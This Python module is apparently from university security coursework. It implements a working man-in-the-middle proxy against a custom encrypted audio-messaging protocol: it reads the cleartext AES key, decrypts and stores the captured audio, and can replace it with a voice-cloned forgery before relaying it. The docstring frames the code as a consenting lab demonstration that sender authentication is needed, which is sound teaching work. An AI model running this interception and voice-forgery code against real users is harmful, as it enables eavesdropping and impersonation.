"""
mitm/mitm_proxy.py
==================

CS401 security coursework -- Man-in-the-Middle demonstration module.

PURPOSE (educational / defensive): This module demonstrates, on an isolated lab
network the students own and with a consenting participant, WHY transmitting an
encryption key in the clear is unsafe. It is the "Cryptanalysis (MITM)" part of
the course rubric (passive + active). The intended takeaway is a defensive one:
confidentiality alone is not enough -- messages also need sender authentication
(digital signatures / identity keys), which is written up as the project's
"future work".

Context in the demo: after the attacker machine is placed on the path between the
two peers (ARP spoofing + an iptables redirect, see attack_setup.sh), the
sender's connection lands on this proxy instead of the receiver. This proxy:

  1. reads the incoming message and reads the AES key from the header
     (the key is transmitted in the clear -- the weakness being demonstrated);
  2. decrypts the audio                          -> passive observation;
  3. optionally substitutes a different audio clip, re-encrypting with the same
     key                                          -> active modification;
  4. relays the message to the real receiver.

The audio-substitution step is injected as a `transform` callable, so the engine
can be exercised on a normal laptop with a trivial stub, and the Ubuntu GPU box
can plug in the voice-synthesis module (voice_clone.py) without changing this
file.
"""

import argparse
import os
import socket
import struct
import sys
import threading
import time

# SO_ORIGINAL_DST: on Linux, after an iptables REDIRECT, this socket option on
# the accepted connection returns the ORIGINAL destination (the receiver's IP and
# port the sender was really aiming at) before the redirect rewrote it. This lets
# the proxy relay to the correct port automatically, whatever port the sender used.
_SO_ORIGINAL_DST = 80


def _original_dst(conn: "socket.socket"):
    """Return (ip, port) the connection was originally headed to, or None."""
    try:
        data = conn.getsockopt(socket.SOL_IP, _SO_ORIGINAL_DST, 16)
        port = struct.unpack("!H", data[2:4])[0]
        ip = socket.inet_ntoa(data[4:8])
        return ip, port
    except Exception:
        return None
from dataclasses import dataclass

# Allow this script to import the project's root modules however it is launched.
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

import crypto_core  # noqa: E402
import protocol     # noqa: E402


@dataclass
class Intercept:
    """Record of one captured message, kept for logging and tests."""
    key: bytes
    real_audio: bytes
    forwarded_audio: bytes   # equals real_audio in passive mode
    sender_ip: str
    timestamp: float
    nonce: bytes = b""       # raw header nonce (for the before/after view)
    ciphertext: bytes = b""  # the encrypted bytes exactly as seen on the wire
    tag: bytes = b""         # GCM auth tag
    cipher: int = 0          # crypto_core.CIPHER_AES / CIPHER_DES


class MitmProxy:
    """A relaying TCP proxy that observes (passive) or substitutes (active) the
    audio before forwarding it to the real receiver."""

    def __init__(
        self,
        listen_port: int,
        target_host: str,
        target_port: int,
        mode: str = "passive",          # "passive" | "active" | "hold"
        transform=None,                 # callable(real_audio) -> substitute_audio
        loot_dir: str = "captures",
        listen_host: str = "0.0.0.0",
        extra_ports=None,               # also accept DIRECT connections on these
    ):
        # passive = eavesdrop, still deliver the original to the receiver.
        # active  = replace the audio and deliver the forgery immediately.
        # hold    = CUT the channel: intercept but deliver NOTHING; the receiver
        #           only gets a message when the attacker forges one (Phase 4).
        assert mode in ("passive", "active", "hold")
        self.listen_host = listen_host
        self.listen_port = listen_port
        # Extra ports let the proxy also receive DIRECT connections (no ARP /
        # no iptables redirect): the sender just points at the attacker's IP on
        # this port. Reliable on any WiFi where ARP spoofing is blocked.
        self.extra_ports = list(extra_ports or [])
        self.target_host = target_host
        self.target_port = target_port
        self.mode = mode
        self.transform = transform
        self.loot_dir = loot_dir

        self._intercepts: list[Intercept] = []
        self._lock = threading.Lock()
        self._server_socks: list[socket.socket] = []
        self._threads: list[threading.Thread] = []
        self._listen_ports: set[int] = set()   # all ports WE listen on
        self._own_ips: set[str] = set()        # this host's own IPs (loop guard)
        self._active = 0                       # in-flight handlers (flood cap)
        self.max_active = 40                   # hard ceiling: never flood
        self._running = False

        os.makedirs(self.loot_dir, exist_ok=True)

    @staticmethod
    def _local_ips() -> set:
        ips = {"127.0.0.1", "0.0.0.0", "localhost", "::1"}
        try:
            host = socket.gethostname()
            for info in socket.getaddrinfo(host, None):
                ips.add(info[4][0])
        except Exception:
            pass
        try:  # the primary outbound IP
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80)); ips.add(s.getsockname()[0]); s.close()
        except Exception:
            pass
        return ips

    def _would_loop(self, host: str, port: int) -> bool:
        """True if relaying to (host, port) would hit one of OUR own listeners."""
        return port in self._listen_ports and host in self._own_ips

    # -- lifecycle ---------------------------------------------------------
    def _bind(self, port: int) -> socket.socket:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.bind((self.listen_host, port))
        s.listen(5)
        return s

    def start(self) -> None:
        self._running = True
        # primary port (redirected traffic lands here)
        primary = self._bind(self.listen_port)
        self.listen_port = primary.getsockname()[1]
        self._server_socks.append(primary)
        # extra direct-connect ports (sender points straight at us)
        for p in self.extra_ports:
            if p and p != self.listen_port:
                try:
                    self._server_socks.append(self._bind(p))
                except OSError as exc:
                    print(f"[proxy] could not bind extra port {p}: {exc}")
        self._listen_ports = {s.getsockname()[1] for s in self._server_socks}
        self._own_ips = self._local_ips()
        for s in self._server_socks:
            t = threading.Thread(target=self._accept_loop, args=(s,), daemon=True)
            t.start()
            self._threads.append(t)
        ports = ", ".join(str(s.getsockname()[1]) for s in self._server_socks)
        print(f"[proxy] listening on {self.listen_host}:[{ports}], "
              f"relaying to {self.target_host}:{self.target_port} [mode={self.mode}]")

    def stop(self) -> None:
        self._running = False
        for s in self._server_socks:
            try:
                s.close()
            except Exception:
                pass

    def get_intercepts(self) -> list[Intercept]:
        with self._lock:
            return list(self._intercepts)

    # -- relay logic -------------------------------------------------------
    def _accept_loop(self, server_sock) -> None:
        while self._running:
            try:
                conn, addr = server_sock.accept()
            except OSError:
                break
            # Hard flood cap: if too many handlers are already in flight (e.g. a
            # misconfiguration caused a relay loop), drop new connections instead
            # of melting the machine.
            with self._lock:
                if self._active >= self.max_active:
                    too_many = True
                else:
                    self._active += 1
                    too_many = False
            if too_many:
                print(f"[proxy] FLOOD GUARD: {self._active} active handlers — dropping "
                      f"{addr}. Likely a relay loop; check the receiver IP is set.")
                conn.close()
                continue
            try:
                self._handle(conn, addr)
            except Exception as exc:
                print(f"[proxy] error handling {addr}: {exc}")
            finally:
                conn.close()
                with self._lock:
                    self._active -= 1

    def _handle(self, conn: socket.socket, addr) -> None:
        # Where was this connection really headed? After an iptables REDIRECT the
        # original destination (receiver IP + the port the sender chose) is
        # recoverable via SO_ORIGINAL_DST. Use it so we relay to the right port
        # no matter which port the sender used. Fall back to the configured
        # target when it is unavailable (e.g. a direct, non-redirected connect).
        rhost, rport = self.target_host, self.target_port
        odst = _original_dst(conn)
        # Use the recovered destination ONLY if it isn't one of our own listening
        # ports — otherwise a direct connection would make us relay to ourselves.
        if odst and odst[1] not in self._listen_ports:
            rhost, rport = odst

        # (1) read the message; the key is in the clear in the header
        key, nonce, ciphertext, tag, cipher = protocol.read_message(conn)
        print(f"\n[proxy] captured a {crypto_core.CIPHER_NAMES.get(cipher, cipher)} "
              f"message from {addr[0]} (originally to {rhost}:{rport})")
        print(f"[proxy] key read from header: {key.hex()}")

        # (2) decrypt -- passive observation
        real_audio = crypto_core.decrypt(key, nonce, ciphertext, tag, cipher)
        print(f"[proxy] decrypted {len(real_audio):,} bytes")
        real_path = self._save(real_audio, prefix="real")
        print(f"[proxy] saved observed audio -> {real_path}")

        # (3) choose what to relay
        out_wire = None
        if self.mode == "hold":
            forwarded_audio = b""   # channel is cut: deliver nothing
            print("[proxy] hold: channel CUT — receiver gets nothing until a forgery")
        elif self.mode == "passive":
            forwarded_audio = real_audio
            out_wire = protocol.pack(key, nonce, ciphertext, tag, cipher)  # unchanged
            print("[proxy] passive: relaying the original message unchanged")
        else:  # active
            substitute = self.transform(real_audio) if self.transform else real_audio
            forwarded_audio = substitute
            sub_path = self._save(substitute, prefix="substitute")
            print(f"[proxy] active: substituted audio -> {sub_path}")
            # re-encrypt the substitute with the same key + cipher (fresh nonce)
            n2, ct2, tag2 = crypto_core.encrypt(substitute, key, cipher)
            out_wire = protocol.pack(key, n2, ct2, tag2, cipher)
            print("[proxy] re-encrypted substitute with the same key")

        # (4) relay to the real receiver on its real port (unless the channel is cut)
        if out_wire is not None and self._would_loop(rhost, rport):
            # Relaying here would connect back to our own listener -> infinite loop
            # (this happens when the receiver IP is not configured and defaults to
            # localhost). Refuse, and tell the operator exactly what to fix.
            print(f"[proxy] LOOP GUARD: refusing to relay to self ({rhost}:{rport}). "
                  f"Set the RECEIVER's real IP in Phase 1 (it is not configured).")
            out_wire = None
            forwarded_audio = b""
        if out_wire is not None:
            try:
                with socket.create_connection((rhost, rport), timeout=10) as fwd:
                    fwd.sendall(out_wire)
                print(f"[proxy] relayed to {rhost}:{rport}")
            except Exception as exc:
                print(f"[proxy] could not relay to receiver: {exc}")

        with self._lock:
            self._intercepts.append(
                Intercept(key, real_audio, forwarded_audio, addr[0], time.time(),
                          nonce=nonce, ciphertext=ciphertext, tag=tag, cipher=cipher)
            )

    def _save(self, audio: bytes, prefix: str) -> str:
        name = f"{prefix}_{int(time.time() * 1000)}.wav"
        path = os.path.join(self.loot_dir, name)
        with open(path, "wb") as f:
            f.write(audio)
        return path


# ---------------------------------------------------------------------------
# Command line entry point (used on the Ubuntu lab machine).
#   passive:  python mitm/mitm_proxy.py --target-host <receiver-ip> --mode passive
#   active:   python mitm/mitm_proxy.py --target-host <receiver-ip> --mode active \
#                    --fake-text "the message to synthesise in the sender's voice"
# In active mode it lazily imports voice_clone (XTTS) and uses the observed audio
# as the reference voice. That import only works on the GPU box with torch/XTTS,
# which is why it is deferred to here and not at the top of the file.
# ---------------------------------------------------------------------------
def _build_active_transform(fake_text: str):
    import voice_clone  # lazy: only needed/available on the Ubuntu GPU machine

    def transform(real_audio: bytes) -> bytes:
        # use the observed audio as the reference voice, synthesise `fake_text`
        return voice_clone.synthesize(reference_wav=real_audio, text=fake_text)

    return transform


def main() -> None:
    parser = argparse.ArgumentParser(description="CS401 MITM demonstration proxy")
    parser.add_argument("--listen-host", default="0.0.0.0")
    parser.add_argument("--listen-port", type=int, default=protocol_default_port())
    parser.add_argument("--target-host", required=True, help="the real receiver's IP")
    parser.add_argument("--target-port", type=int, default=protocol_default_port())
    parser.add_argument("--mode", choices=["passive", "active"], default="passive")
    parser.add_argument("--fake-text", default="",
                        help="active mode: text to synthesise in the sender's voice")
    parser.add_argument("--loot-dir", default="captures")
    args = parser.parse_args()

    transform = None
    if args.mode == "active":
        if not args.fake_text:
            parser.error("--fake-text is required in active mode")
        transform = _build_active_transform(args.fake_text)

    proxy = MitmProxy(
        listen_port=args.listen_port,
        target_host=args.target_host,
        target_port=args.target_port,
        mode=args.mode,
        transform=transform,
        loot_dir=args.loot_dir,
    )
    proxy.start()
    print("[proxy] running; press Ctrl+C to stop")
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        proxy.stop()
        print("\n[proxy] stopped")


def protocol_default_port() -> int:
    import netcore
    return netcore.DEFAULT_PORT


if __name__ == "__main__":
    main()
